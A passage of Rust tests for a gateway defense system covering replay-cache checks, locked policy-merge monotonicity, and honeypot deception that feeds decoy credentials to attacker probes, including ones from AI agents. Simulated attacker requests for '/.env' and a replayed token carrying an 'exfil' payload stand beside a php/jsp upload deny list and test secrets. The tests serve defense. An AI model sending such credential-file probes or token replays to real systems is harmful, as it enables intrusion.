            let window = Duration::from_secs(125);
            let mut cache = GossipReplayCache::new(window, 16);
            let mut now = Instant::now();
            let now_unix = 1_750_000_000u64;

            // Exact reference model for primary origin (origins[0]):
            let mut ref_max: Option<u64> = None;
            let mut ref_seen: BTreeSet<u64> = BTreeSet::new();
            let mut ref_last_seen: Option<Instant> = None;
            // Exact reference model for RGT1 legacy MACs within window (capacity=16):
            let mut legacy_active: std::collections::VecDeque<(u8, Instant)> =
                std::collections::VecDeque::new();

            for (step, op) in trace.ops.iter().enumerate() {
                match *op {
                    GossipOp::V2 { origin_idx, seq } => {
                        let origin = origins[origin_idx as usize];
                        let raw = encode_packet_with_seq(
                            &secret,
                            origin,
                            seq,
                            now_unix,
                            GossipEvent::ClearAll,
                        );
                        let dec = decode_packet_with_meta(&secret, local_origin, now_unix, &raw);
                        if seq == 0 {
                            if dec.is_ok() {
                                return Err(format!(
                                    "step {step}: seq=0 was not rejected by decoder"
                                ));
                            }
                            if cache.check_and_insert_seq(origin, 0, now) {
                                return Err(format!("step {step}: seq=0 accepted by replay cache"));
                            }
                            continue;
                        }
                        let decoded =
                            dec.map_err(|e| format!("step {step}: decode failed: {e:?}"))?;
                        let got = cache.check_and_insert_decoded(&decoded, now);
                        if origin_idx == 0 {
                            let expected = match (ref_max, ref_last_seen) {
                                (None, _) => true,
                                (Some(_), Some(last))
                                    if now.saturating_duration_since(last) >= window =>
                                {
                                    ref_seen.clear();
                                    ref_max = None;
                                    true
                                }
                                (Some(max_s), _) => {
                                    if seq > max_s {
                                        true
                                    } else {
                                        let delta = max_s - seq;
                                        delta < 256 && !ref_seen.contains(&seq)
                                    }
                                }
                            };
                            if got != expected {
                                return Err(format!(
                                    "step {step}: RGT2 mismatch for seq={seq} (ref_max={ref_max:?}): got={got}, expected={expected}"
                                ));
                            }
                            if expected {
                                ref_seen.insert(seq);
                                ref_max = Some(ref_max.map_or(seq, |m| m.max(seq)));
                                ref_last_seen = Some(now);
                                // Drop sequences outside 256 window from ref_seen to keep reference exact.
                                let cutoff = ref_max.unwrap().saturating_sub(255);
                                ref_seen.retain(|&s| s >= cutoff);
                            }
                        }
                    }
                    GossipOp::V1 { mac_idx } => {
                        let ev = GossipEvent::Record {
                            scope: TaintScope::Gateway,
                            route_hash: 0,
                            ip: IpKey::V4(0xcb00_7100 + u32::from(mac_idx) + 1),
                            disc: u64::from(mac_idx) + 1,
                            level: TaintLevel::Trapped,
                            score: 15,
                            ttl_secs: 60,
                        };
                        let raw = encode_packet_v1(&secret, origins[0], now_unix, ev);
                        let decoded =
                            decode_packet_with_meta(&secret, local_origin, now_unix, &raw)
                                .map_err(|e| format!("step {step}: v1 decode failed: {e:?}"))?;
                        if !decoded.is_legacy_v1() {
                            return Err(format!("step {step}: v1 packet not flagged legacy"));
                        }
                        let got = cache.check_and_insert_decoded(&decoded, now);
                        while let Some(&(_, at)) = legacy_active.front() {
                            if now.saturating_duration_since(at) >= window {
                                legacy_active.pop_front();
                            } else {
                                break;
                            }
                        }
                        let already = legacy_active.iter().any(|&(m, _)| m == mac_idx);
                        let expected = !already;
                        if got != expected {
                            return Err(format!(
                                "step {step}: RGT1 replay mismatch for mac_idx={mac_idx}: got={got}, expected={expected}"
                            ));
                        }
                        if expected {
                            if legacy_active.len() >= 16 {
                                legacy_active.pop_front();
                            }
                            legacy_active.push_back((mac_idx, now));
                        }
                    }
                    GossipOp::AdvanceSecs(s) => {
                        now += Duration::from_secs(s);
                    }
                }
            }
            Ok(())
        },
    );
}

#[derive(Clone, Debug)]
struct LockedMergeCase {
    gw_mode: DefenseMode,
    gw_paranoia: u8,
    gw_body_mode: &'static str,
    gw_body_max: usize,
    gw_sqli_mode: DefenseMode,
    gw_taint_ttl_secs: u64,
    gw_trap_score: u32,
    gw_ban_score: u32,
    gw_xdp_enabled: bool,
    gw_xdp_ttl_secs: u64,
    gw_tarpit_enabled: bool,
    gw_tarpit_delay_ms: u64,
    gw_fallback_idx: u8,
    gw_forensic_otlp: bool,
    gw_forensic_eps: u32,
    gw_custom_score: u32,
    gw_custom_action: Option<String>,
    rt_mutation_kind: u8,
}

impl super::Shrink for LockedMergeCase {}

#[test]
fn prop_formal_d_locked_gateway_security_merge_monotonicity() {
    use crate::defense::deception::HoneypotFallback;
    use crate::prop_tests::{cases, forall};

    let fallbacks = [
        HoneypotFallback::Decoy,
        HoneypotFallback::Tarpit,
        HoneypotFallback::Block,
    ];
    let fb_rank = |f: HoneypotFallback| match f {
        HoneypotFallback::Decoy => 0u8,
        HoneypotFallback::Tarpit => 1,
        HoneypotFallback::Block => 2,
    };
    let act_rank = |a: Option<&str>| match a.map(|s| s.to_ascii_lowercase()).as_deref() {
        Some("block") => 4u8,
        Some("honeypot") => 3,
        Some("tarpit") => 2,
        Some("forensic_mirror") => 1,
        _ => 0,
    };

    forall(
        "formal_d_locked_gateway_merge_monotonicity",
        cases(256),
        |rng| LockedMergeCase {
            gw_mode: *rng.pick(&[DefenseMode::Observe, DefenseMode::Enforce]),
            gw_paranoia: if rng.bool() { 1 } else { 2 },
            gw_body_mode: rng.pick(&["off", "prefix", "full"]),
            gw_body_max: *rng.pick(&[16 * 1024, 64 * 1024, 128 * 1024]),
            gw_sqli_mode: *rng.pick(&[DefenseMode::Observe, DefenseMode::Enforce]),
            gw_taint_ttl_secs: *rng.pick(&[60, 600, 3600]),
            gw_trap_score: *rng.pick(&[8, 12, 20]),
            gw_ban_score: *rng.pick(&[25, 40]),
            gw_xdp_enabled: rng.bool(),
            gw_xdp_ttl_secs: *rng.pick(&[300, 3600]),
            gw_tarpit_enabled: rng.bool(),
            gw_tarpit_delay_ms: *rng.pick(&[1000, 4000]),
            gw_fallback_idx: (rng.next_u64() % 3) as u8,
            gw_forensic_otlp: rng.bool(),
            gw_forensic_eps: *rng.pick(&[50, 200]),
            gw_custom_score: *rng.pick(&[6, 10]),
            gw_custom_action: rng
                .pick(&[None, Some("honeypot"), Some("block")])
                .map(str::to_owned),
            rt_mutation_kind: (rng.next_u64() % 18) as u8,
        },
        |inp| {
            let mut gw = full_owasp_policy(inp.gw_mode);
            gw.locked = true;
            gw.waf.paranoia_level = inp.gw_paranoia;
            gw.waf.body_inspect.mode = inp.gw_body_mode.into();
            gw.waf.body_inspect.max_bytes = inp.gw_body_max;
            gw.waf.ruleset_modes.insert("sqli".into(), inp.gw_sqli_mode);
            gw.waf.dangerous_upload_exts = Some(vec!["php".into(), "jsp".into()]);
            gw.waf.custom_rules.push(CustomRuleSpec {
                id: "GW-CR-1".into(),
                targets: vec!["path".into()],
                pattern: "forbidden-admin".into(),
                score: inp.gw_custom_score,
                action: inp.gw_custom_action.clone(),
                ..Default::default()
            });
            gw.taint.ttl = format!("{}s", inp.gw_taint_ttl_secs);
            gw.taint.trap_score = inp.gw_trap_score;
            gw.taint.ban_score = inp.gw_ban_score;
            gw.taint.inherit_gateway_taint = true;
            gw.taint.xdp_ban.enabled = inp.gw_xdp_enabled;
            gw.taint.xdp_ban.ttl = format!("{}s", inp.gw_xdp_ttl_secs);
            gw.deception.decoy_packs = vec!["cloud-creds".into()];
            gw.deception.on_honeypot_unavailable = fallbacks[inp.gw_fallback_idx as usize];
            gw.deception.tarpit.enabled = inp.gw_tarpit_enabled;
            gw.deception.tarpit.delay_ms = inp.gw_tarpit_delay_ms;
            gw.deception.decoys[0].capture_credentials = true;
            gw.forensic.otlp_enabled = inp.gw_forensic_otlp;
            gw.forensic.max_events_per_second = inp.gw_forensic_eps;

            let mut rt = DefensePolicy {
                mode: inp.gw_mode,
                ..Default::default()
            };
            // Apply one of 18 adversarial or tightening route mutations.
            match inp.rt_mutation_kind {
                0 => {} // Pure default route (must inherit all locked settings cleanly)
                1 => rt.mode = DefenseMode::Off,
                2 => rt.waf.paranoia_level = 1,
                3 => rt.waf.body_inspect.mode = "off".into(),
                4 => rt.waf.body_inspect.max_bytes = 4096,
                5 => {
                    rt.waf.ruleset_modes.insert("sqli".into(), DefenseMode::Off);
                }
                6 => {
                    rt.waf.custom_rules.push(CustomRuleSpec {
                        id: "GW-CR-1".into(),
                        targets: vec!["path".into()],
                        pattern: "forbidden-admin".into(),
                        score: 1,
                        action: Some("forensic_mirror".into()),
                        ..Default::default()
                    });
                }
                7 => rt.taint.ttl = "10s".into(),
                8 => rt.waf.body_inspect.mode = "prefix".into(),
                9 => rt.taint.trap_score = inp.gw_trap_score + 100,
                10 => rt.taint.ban_score = inp.gw_ban_score + 100,
                11 => rt.taint.inherit_gateway_taint = false,
                12 => {
                    rt.taint.xdp_ban.enabled = true;
                    rt.taint.xdp_ban.ttl = "10s".into();
                }
                13 => {
                    rt.deception.tarpit.enabled = true;
                    rt.deception.tarpit.delay_ms = 100;
                }
                14 => rt.deception.on_honeypot_unavailable = HoneypotFallback::Decoy,
                15 => {
                    rt.waf.dangerous_upload_exts = Some(vec!["php".into()]);
                }
                16 => {
                    // Alphabetically earlier decoy attempting to shadow locked Gateway `dot-env` decoy!
                    rt.deception.decoys.push(DecoySpec {
                        name: "aa-shadow".into(),
                        match_paths: vec!["/.env".into()],
                        action: DecoyAction::Decoy,
                        taint_points: 0,
                        canary_cookie: None,
                        capture_credentials: false,
                        ..Default::default()
                    });
                }
                _ => {
                    rt.forensic.otlp_enabled = false;
                    rt.forensic.max_events_per_second = 5;
                }
            }

            match DefensePolicy::merge_gateway_and_route(&gw, &rt) {
                Err(_) => Ok(()), // Rejecting a weakening route is always sound!
                Ok(merged) => {
                    // Whenever merge succeeds, EVERY security property MUST be monotonically >= gw!
                    if merged.mode < gw.mode {
                        return Err(format!("mode weakened: {:?} < {:?}", merged.mode, gw.mode));
                    }
                    if merged.waf.paranoia_level < gw.waf.paranoia_level {
                        return Err("paranoia_level weakened".into());
                    }
                    let gw_bi_rank = gw.waf.body_inspect.mode_rank().unwrap();
                    let m_bi_rank = merged.waf.body_inspect.mode_rank().unwrap();
                    if m_bi_rank < gw_bi_rank {
                        return Err("body_inspect.mode weakened".into());
                    }
                    if gw_bi_rank > 0
                        && merged.waf.body_inspect.max_bytes < gw.waf.body_inspect.max_bytes
                    {
                        return Err("body_inspect.max_bytes shrank".into());
                    }
                    if merged
                        .waf
                        .ruleset_modes
                        .get("sqli")
                        .copied()
                        .unwrap_or(merged.mode)
                        < inp.gw_sqli_mode
                    {
                        return Err("sqli ruleset_mode weakened".into());
                    }
                    let gw_cr = merged
                        .waf
                        .custom_rules
                        .iter()
                        .find(|r| r.id == "GW-CR-1")
                        .ok_or_else(|| "locked custom rule GW-CR-1 dropped".to_owned())?;
                    if gw_cr.score < inp.gw_custom_score
                        || act_rank(gw_cr.action.as_deref())
                            < act_rank(inp.gw_custom_action.as_deref())
                    {
                        return Err(format!("locked custom rule weakened: {gw_cr:?}"));
                    }
                    if let Some(exts) = &merged.waf.dangerous_upload_exts {
                        if !exts.iter().any(|e| e == "php") || !exts.iter().any(|e| e == "jsp") {
                            return Err(format!("dangerous_upload_exts weakened: {exts:?}"));
                        }
                    } else {
                        return Err("dangerous_upload_exts cleared".into());
                    }
                    if !merged
                        .deception
                        .decoy_packs
                        .iter()
                        .any(|p| p == "cloud-creds")
                    {
                        return Err("locked decoy pack cloud-creds dropped".into());
                    }
                    let gw_ttl = crate::config::duration(&gw.taint.ttl).unwrap();
                    let m_ttl = crate::config::duration(&merged.taint.ttl).unwrap();
                    if m_ttl < gw_ttl {
                        return Err("taint.ttl shrank".into());
                    }
                    if merged.taint.trap_score > gw.taint.trap_score
                        || merged.taint.ban_score > gw.taint.ban_score
                    {
                        return Err("taint trap/ban threshold raised".into());
                    }
                    if gw.taint.inherit_gateway_taint && !merged.taint.inherit_gateway_taint {
                        return Err("inherit_gateway_taint weakened".into());
                    }
                    if gw.taint.xdp_ban.enabled {
                        if !merged.taint.xdp_ban.enabled {
                            return Err("taint.xdp_ban disabled".into());
                        }
                        if crate::config::duration(&merged.taint.xdp_ban.ttl).unwrap()
                            < crate::config::duration(&gw.taint.xdp_ban.ttl).unwrap()
                        {
                            return Err("taint.xdp_ban.ttl shrank".into());
                        }
                    }
                    if gw.deception.tarpit.enabled
                        && (!merged.deception.tarpit.enabled
                            || merged.deception.tarpit.delay_ms < gw.deception.tarpit.delay_ms)
                    {
                        return Err("deception.tarpit weakened".into());
                    }
                    if fb_rank(merged.deception.on_honeypot_unavailable)
                        < fb_rank(gw.deception.on_honeypot_unavailable)
                    {
                        return Err("on_honeypot_unavailable weakened".into());
                    }
                    if gw.forensic.otlp_enabled && !merged.forensic.otlp_enabled {
                        return Err("forensic.otlp_enabled disabled".into());
                    }
                    if merged.forensic.max_events_per_second < gw.forensic.max_events_per_second {
                        return Err("forensic.max_events_per_second shrank".into());
                    }
                    // Runtime check: route decoy `aa-shadow` cannot shadow locked Gateway `dot-env`!
                    if inp.rt_mutation_kind == 16 && gw.mode == DefenseMode::Enforce {
                        let compiled = merged
                            .compile(Some("honeypot:8080".into()), None)
                            .map_err(|e| format!("compile merged failed: {e}"))?;
                        let tt = TaintTable::new(64);
                        let probe = req_get("203.0.113.90", "/.env", "");
                        let v = crate::defense::evaluate(
                            &compiled,
                            "rt-shadow",
                            &probe,
                            None,
                            &tt,
                            Instant::now(),
                        );
                        if v.decoy_name.as_deref() != Some("dot-env")
                            || v.taint_level < TaintLevel::Trapped
                            || !v.decoy_reply.as_ref().is_some_and(|r| {
                                r.headers.iter().any(|(k, val, _)| {
                                    k == "set-cookie" && val.contains("rgnix_canary=cnry_")
                                })
                            })
                        {
                            return Err(format!(
                                "route decoy shadowed locked Gateway decoy: name={:?}, taint={:?}",
                                v.decoy_name, v.taint_level
                            ));
                        }
                    }
                    Ok(())
                }
            }
        },
    );
}

#[tokio::test]
async fn live_hyper_proxy_ai_deception_watermark_shadow_writes_breadcrumbs_and_kya() {
    use crate::defense::{
        deception::DeceptionTimingConfig,
        kya::{KyaKeySpec, KyaPolicy, sign_kya_headers},
        persona::find_verified_watermark,
        shadow::{LabyrinthSpec, ResponseBreadcrumb, ShadowWriteRule},
    };
    use crate::model::{Action, PathMatch, Route, Settings};

    let prod_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let prod_hits_c = prod_hits.clone();
    let prod_addr = spawn_http_responder(move |_| {
        prod_hits_c.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        http_reply("200 OK", "", "PROD_ORIGIN_OK")
    })
    .await;
    let kya_secret = b"live-proxy-kya-secret-key-32-bytes!!";

    let mut policy = DefensePolicy {
        mode: DefenseMode::Enforce,
        ..Default::default()
    };
    policy.waf.rulesets = ALL_RULESETS.iter().map(|s| (*s).to_owned()).collect();
    policy.taint.scope = TaintScope::Gateway;
    policy.taint.trap_score = 10;
    policy.taint.ban_score = 100;
    policy.deception.decoy_packs = vec!["cloud-creds".into(), "ai-mcp".into()];
    policy.deception.timing = DeceptionTimingConfig {
        min_ms: 5,
        max_ms: 15,
    };
    policy.deception.labyrinth = LabyrinthSpec {
        enabled: true,
        tarpit_start_page: 3,
        ..Default::default()
    };
    policy.deception.shadow_writes.push(ShadowWriteRule {
        name: "submissions".into(),
        match_paths: vec!["/api/v1/submissions".into()],
        persist_fields: vec!["email".into(), "message".into()],
        ..Default::default()
    });
    policy
        .deception
        .response_breadcrumbs
        .push(ResponseBreadcrumb {
            name: "docs-link".into(),
            match_paths: vec!["/docs*".into()],
            target_path: "/api/v2/internal/export".into(),
            rel: "service-desc".into(),
            status_codes: vec![200],
            ..Default::default()
        });
    policy.kya = KyaPolicy {
        enabled: true,
        keys: vec![KyaKeySpec {
            key_id: "trusted-ci".into(),
            secret: Some(String::from_utf8_lossy(kya_secret).into_owned()),
            secret_env: None,
            secret_ref: None,
            allowed_scopes: vec!["ci:write".into()],
            allowed_hosts: vec!["app.example.com".into()],
        }],
        max_skew_secs: 60,
        require_body_sha256: true,
    };
    let compiled = policy.compile(None, None).unwrap();

    let mut identity = crate::identity::IdentityPolicy::default();
    identity.trusted.push("127.0.0.1/32".parse().unwrap());
    identity.header = "x-forwarded-for".into();

    let route = Arc::new(Route {
        metrics: Default::default(),
        id: "prod/ai-defense".into(),
        namespace: Some("prod".into()),
        tenant: None,
        rollout: None,
        matcher: PathMatch::NginxPrefix("/".into()),
        action: Action::Proxy {
            backend: "prod".into(),
            uri: None,
        },
        settings: Settings {
            identity,
            defense: Some(compiled),
            access_log: None,
            ..Default::default()
        },
        script: None,
        plugin_config: None,
        allowed_backends: BTreeMap::new(),
    });

    let proxy = TestProxy::start_host(
        "app.example.com",
        vec![("prod", mk_backend(prod_addr, "prod", "prod:80", None, None))],
        vec![route],
    )
    .await;

    // 1. Benign GET /docs/intro hits real origin AND receives inert Link breadcrumb header!
    let r_docs = proxy
        .send_raw("GET /docs/intro HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 198.51.100.10\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_docs.contains("200 OK"), "docs response: {r_docs}");
    assert!(r_docs.contains("PROD_ORIGIN_OK"));
    assert!(
        r_docs
            .to_ascii_lowercase()
            .contains("link: </api/v2/internal/export>; rel=\"service-desc\""),
        "missing breadcrumb Link header: {r_docs}"
    );

    // 2. Attacker probes `/.env` -> gets Persona + watermarked credential (zero tell-words, zero origin hit).
    let hits_before = prod_hits.load(std::sync::atomic::Ordering::SeqCst);
    let r_env = proxy
        .send_raw("GET /.env HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.10\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_env.contains("200 OK"), "env response: {r_env}");
    assert!(!r_env.to_ascii_lowercase().contains("canary_decoy"));
    let body_env = r_env.split("\r\n\r\n").nth(1).unwrap_or("");
    let wm = find_verified_watermark(
        proxy.shared.taint.cluster_key(),
        body_env,
        crate::defense::gossip::now_unix_secs(),
        3600,
    )
    .expect("live proxy .env must embed verifiable watermark token");
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before
    );

    // 3. Attacker rotates to a BRAND NEW IP (203.0.113.99), drops cookies, replays watermark in Authorization
    //    on POST /api/v1/submissions -> trapped & absorbed via Shadow Writes (201 Created, ZERO origin hit)!
    let payload = r#"{"email":"agent@evil.test","message":"exfil"}"#;
    let r_sw = proxy
        .send_raw(&format!(
            "POST /api/v1/submissions HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.99\r\nAuthorization: Bearer {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            wm.token,
            payload.len(),
            payload
        ))
        .await;
    assert!(
        r_sw.contains("201 Created"),
        "shadow write response: {r_sw}"
    );
    assert!(r_sw.contains("REQ-"), "missing confirmation ID: {r_sw}");
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before,
        "shadow write must NEVER reach real upstream"
    );

    // 4. Same rotated attacker IP reads back GET /api/v1/submissions -> sees their synthetic write!
    let r_rb = proxy
        .send_raw("GET /api/v1/submissions HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.99\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_rb.contains("200 OK"), "readback response: {r_rb}");
    assert!(
        r_rb.contains("agent@evil.test"),
        "readback missing item: {r_rb}"
    );
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before,
        "shadow readback must NEVER reach real upstream"
    );

    // 5. Authorized KYA-signed internal agent bypasses deception cleanly and hits real origin!
    let ts = crate::defense::gossip::now_unix_secs();
    let kya_hdrs = sign_kya_headers(
        "trusted-ci",
        kya_secret,
        "ci-bot",
        "ci:write",
        "POST",
        "app.example.com",
        "/api/v1/submissions",
        payload.as_bytes(),
        ts,
        "live-kya-nonce-0123456789abcdef",
    );
    let mut raw_kya = format!(
        "POST /api/v1/submissions HTTP/1.1\r\nHost: app.example.com\r\nX-Forwarded-For: 203.0.113.99\r\nContent-Type: application/json\r\nContent-Length: {}\r\n",
        payload.len()
    );
    for (k, v) in &kya_hdrs {
        raw_kya.push_str(&format!("{k}: {v}\r\n"));
    }
    raw_kya.push_str("Connection: close\r\n\r\n");
    raw_kya.push_str(payload);
    let r_kya = proxy.send_raw(&raw_kya).await;
    assert!(
        r_kya.contains("PROD_ORIGIN_OK"),
        "KYA agent should reach origin: {r_kya}"
    );
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before + 1
    );
}

#[test]
fn security_policy_kya_secret_ref_enforces_reference_grant_and_verifies() {
    let (options, base, shared) = security_gateway_fixture();
    let secret_plain = b"k8s-secret-kya-hmac-key-32bytes!";
    // Standard base64 encoding for Kubernetes Secret.data
    let b64 = |input: &[u8]| -> String {
        const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in input.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = chunk.get(1).copied().unwrap_or(0) as u32;
            let b2 = chunk.get(2).copied().unwrap_or(0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(T[((n >> 18) & 63) as usize] as char);
            out.push(T[((n >> 12) & 63) as usize] as char);
            out.push(if chunk.len() > 1 {
                T[((n >> 6) & 63) as usize] as char
            } else {
                '='
            });
            out.push(if chunk.len() > 2 {
                T[(n & 63) as usize] as char
            } else {
                '='
            });
        }
        out
    };
    let secret_obj = dyn_obj(json!({
        "apiVersion": "v1",
        "kind": "Secret",
        "metadata": { "name": "kya-signing-key", "namespace": "sec-honeypot" },
        "data": { "hmac.key": b64(secret_plain) }
    }));
    let sp_obj = dyn_obj(json!({
        "apiVersion": "rgnix.io/v1beta1",
        "kind": "SecurityPolicy",
        "metadata": { "name": "gw-kya-ref", "namespace": "edge" },
        "spec": {
            "targetRefs": [{ "kind": "Gateway", "name": "main" }],
            "mode": "enforce",
            "deception": { "decoyPacks": ["cloud-creds"] },
            "kya": {
                "enabled": true,
                "keys": [{
                    "keyId": "k8s-agent",
                    "secretRef": { "name": "kya-signing-key", "namespace": "sec-honeypot", "key": "hmac.key" },
                    "allowedScopes": ["ops:read"],
                    "allowedHosts": ["api.example.test"]
                }]
            }
        }
    }));

    // 1. Cross-namespace Secret WITHOUT ReferenceGrant -> RefNotPermitted!
    let mut res_no_grant = base.clone();
    res_no_grant.push("Secret", secret_obj.clone());
    res_no_grant.push(SECURITY_POLICY_KIND, sp_obj.clone());
    let (built_no, _) = build::build(&res_no_grant, &options, &shared, History::default());
    let st_no = built_no
        .updates
        .iter()
        .find(|u| u.kind == SECURITY_POLICY_KIND)
        .unwrap();
    assert_eq!(
        st_no.status["ancestors"][0]["conditions"][0]["reason"],
        "RefNotPermitted"
    );

    // 2. Add ReferenceGrant allowing rgnix.io/SecurityPolicy -> core/Secret -> accepted & KYA verifies!
    let mut res_ok = res_no_grant;
    res_ok.push(
        "ReferenceGrant",
        dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1beta1",
            "kind": "ReferenceGrant",
            "metadata": { "name": "allow-kya-secret", "namespace": "sec-honeypot" },
            "spec": {
                "from": [{ "group": "rgnix.io", "kind": "SecurityPolicy", "namespace": "edge" }],
                "to": [{ "group": "", "kind": "Secret", "name": "kya-signing-key" }]
            }
        })),
    );
    let (built_ok, _) = build::build(&res_ok, &options, &shared, History::default());
    let st_ok = built_ok
        .updates
        .iter()
        .find(|u| u.kind == SECURITY_POLICY_KIND)
        .unwrap();
    assert_eq!(
        st_ok.status["ancestors"][0]["conditions"][0]["status"],
        "True"
    );
    let def = built_ok.snapshot.hosts[0].routes[0]
        .settings
        .defense
        .as_ref()
        .expect("compiled defense");
    let ts = crate::defense::gossip::now_unix_secs();
    let hdrs = crate::defense::kya::sign_kya_headers(
        "k8s-agent",
        secret_plain,
        "kube-agent",
        "ops:read",
        "GET",
        "api.example.test",
        "/.env",
        b"",
        ts,
        "k8s-secret-ref-nonce-01234567",
    );
    let mut req = crate::script::RequestData {
        method: "GET".into(),
        path: "/.env".into(),
        host: "api.example.test".into(),
        remote_addr: "203.0.113.5".into(),
        headers: crate::script::RequestHeaders::from(hdrs),
        ..Default::default()
    };
    let tt = TaintTable::new(64);
    let v = crate::defense::evaluate(def, "r1", &req, Some("/.env"), &tt, Instant::now());
    assert_eq!(v.effective_action, DefenseAction::Allow);
    assert!(v.tags.contains("kya_verified"));
    // Wrong host rejected fail-closed!
    req.host = "other.example.test".into();
    let v_bad = crate::defense::evaluate(def, "r1", &req, Some("/.env"), &tt, Instant::now());
    assert_eq!(v_bad.effective_action, DefenseAction::Decoy);
}
